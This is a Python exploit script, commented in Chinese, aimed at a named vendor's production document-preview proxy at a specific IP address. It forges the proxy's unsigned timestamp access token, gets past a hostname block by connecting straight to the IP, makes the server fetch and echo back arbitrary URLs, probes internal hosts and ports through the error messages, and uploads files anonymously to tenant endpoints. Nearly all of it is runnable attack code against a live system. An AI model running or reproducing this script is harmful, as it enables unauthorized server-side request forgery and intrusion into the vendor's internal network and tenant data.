#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Udesk 白标 s2 集群 文档预览代理 WOPI 零鉴权任意 URL 抓取 + 逐字节回显
preview-proxy.s2.udesk.cn (47.102.11.200)   ——   server-side request validation (non-blind)

契约（与 s5/s9/s11/s12 同族）:
  fid          = encodeURIComponent(decodeURIComponent(url)).replace('%2F','/') 后
                 逐字符 charCodeAt(i).toString(16) 拼接
  access_token = hex("oss_" + unix秒)          # 无签名，仅时间戳窗口校验
  GET /preview/wopi/files/{fid}/contents?access_token={tok}

s2 集群特有:
  * 出口代理按主机名封 preview-proxy.s2.udesk.cn:80（返回 "msg: ...:80 is ban"）：
    --dial-ip 47.102.11.200 + Host 头绕过。
  * 自控对象: 租户 <tenant>.s2.udesk.cn 上匿名两步上传
      POST /spa1/upload_base64_file  (JSON key/marking/img_base64)
        -> {"src": "http://s2-cs-pub-std.kefutoutiao.com/chat_upload/tidNN/<key>", "code":1000}
      POST /spa1/attachments         (form attachment[qiniu_key|bucket|storage_policy])
        -> {"code":1000,"src":"https://...OSSAccessKeyId=...&Expires=...&Signature=..."}

判据:
  200 + Content-Disposition: attachment; filename="<上游 key>" 且 body sha256 与自控对象一致 -> 成立
  400 "时间戳过期, 请重新点击预览"            -> token 时间戳越界（now-3600 被拒）
  400 MissingServletRequestParameterException -> 缺 access_token
  500 ArrayIndexOutOfBoundsException          -> token 仅校验 oss_ 前缀（无签名）
  500 java.net.ConnectException "Connection refused" -> 目标端口关闭（端口 oracle）
"""
import argparse
import base64
import sys
import time
from urllib.parse import quote, unquote, urlparse

import requests

DEFAULT_HOST = "preview-proxy.s2.udesk.cn"
DIAL_IP = "47.102.11.200"      # 主机名被封时用 IP + Host


def js_encode_uri_component(s):
    return quote(s, safe="!~*'()")


def ne(url):
    """目标 URL -> WOPI 文件 ID（逐字符 charCode 十六进制；UTF-16 码元，BMP 内与 JS 等价）"""
    u = js_encode_uri_component(unquote(url)).replace("%2F", "/")
    return "".join(format(ord(c), "x") for c in u)


def wopi_token(epoch=None):
    ts = int(time.time()) if epoch is None else int(epoch)
    return ("oss_%d" % ts).encode().hex()


def _sess():
    s = requests.Session()
    s.trust_env = False        # 关键：不吃系统/mitm 代理，否则错误码与 302 会被改写
    return s


def fetch(target_url, dial_ip=None, host=DEFAULT_HOST, ts_offset=0, max_bytes=8192):
    fid = ne(target_url)
    tok = wopi_token(time.time() + ts_offset)
    path = "/preview/wopi/files/%s/contents?access_token=%s" % (fid, tok)
    if dial_ip:
        full = "http://%s%s" % (dial_ip, path)
        headers = {"Host": host}
    else:
        full = "https://%s%s" % (host, path)
        headers = {}
    print("[*] target :", target_url)
    print("[*] fid    :", fid)
    print("[*] token  :", tok, "=>", "oss_%d" % (time.time() + ts_offset))
    r = _sess().get(full, headers=headers, allow_redirects=False, timeout=90)
    print("[*] HTTP", r.status_code, "len=%d" % len(r.content),
          "content-type=%s" % r.headers.get("content-type"))
    cd = r.headers.get("content-disposition")
    if cd:
        print("[*] content-disposition:", cd)
    sys.stdout.buffer.write(b"\n---- body (head) ----\n")
    sys.stdout.buffer.write(r.content[:max_bytes])
    sys.stdout.buffer.write(b"\n")
    return r


def upload(tenant_host, key, content, marking="client.chat_upload",
           bucket="s2-cs-pub-std", policy="ali", dial_ip=None):
    """匿名两步上传，返回可被预览代理抓取的上游签名 URL"""
    s = _sess()
    base = ("http://%s" % dial_ip) if dial_ip else ("https://%s" % tenant_host)
    headers = {"Host": tenant_host} if dial_ip else {}
    r1 = s.post(base + "/spa1/upload_base64_file", timeout=30,
                headers=dict(headers, **{"Content-Type": "application/json"}),
                json={"key": key, "marking": marking,
                      "img_base64": base64.b64encode(content).decode()})
    print("[1] upload_base64_file ->", r1.status_code, r1.text[:300])
    raw = r1.json()
    qiniu_key = urlparse(raw["src"]).path.lstrip("/")
    r2 = s.post(base + "/spa1/attachments", headers=headers, timeout=30,
                data={"attachment[qiniu_key]": qiniu_key,
                      "attachment[bucket]": bucket,
                      "attachment[storage_policy]": policy})
    print("[2] attachments ->", r2.status_code, r2.text[:400])
    return r2.json().get("src")


def oracle(target_host_port, dial_ip=DIAL_IP, host=DEFAULT_HOST):
    """端口 oracle：target_host_port 如 a-127-0-0-1.nip.io:80 / a-10-0-0-5-8080.nip.io"""
    return fetch("http://%s/" % target_host_port, dial_ip=dial_ip, host=host)


def main():
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest="mode", required=True)

    f = sub.add_parser("fetch", help="让预览代理抓取并回显任意 URL")
    f.add_argument("url")
    f.add_argument("--dial-ip", default=None, help="主机名被封时填 %s" % DIAL_IP)
    f.add_argument("--host", default=DEFAULT_HOST)
    f.add_argument("--ts-offset", type=int, default=0, help="token 时间偏移（负=过期对照）")

    u = sub.add_parser("upload", help="租户侧匿名上传自控对象并取签名 URL")
    u.add_argument("--tenant", required=True, help="<tenant>.s2.udesk.cn")
    u.add_argument("--key", default="self_%d.txt" % int(time.time()))
    u.add_argument("--content", default="MARKER")
    u.add_argument("--dial-ip", default=None)

    o = sub.add_parser("oracle", help="内网主机/端口可达性探测")
    o.add_argument("--target", required=True, help="如 a-127-0-0-1.nip.io:80")
    o.add_argument("--dial-ip", default=DIAL_IP)
    o.add_argument("--host", default=DEFAULT_HOST)

    a = ap.parse_args()
    if a.mode == "fetch":
        r = fetch(a.url, a.dial_ip, a.host, a.ts_offset)
        return 0 if r.status_code == 200 else 1
    if a.mode == "upload":
        print(upload(a.tenant, a.key, a.content.encode(), dial_ip=a.dial_ip))
        return 0
    if a.mode == "oracle":
        r = oracle(a.target, a.dial_ip, a.host)
        return 0 if r.status_code != 500 else 2


if __name__ == "__main__":
    sys.exit(main())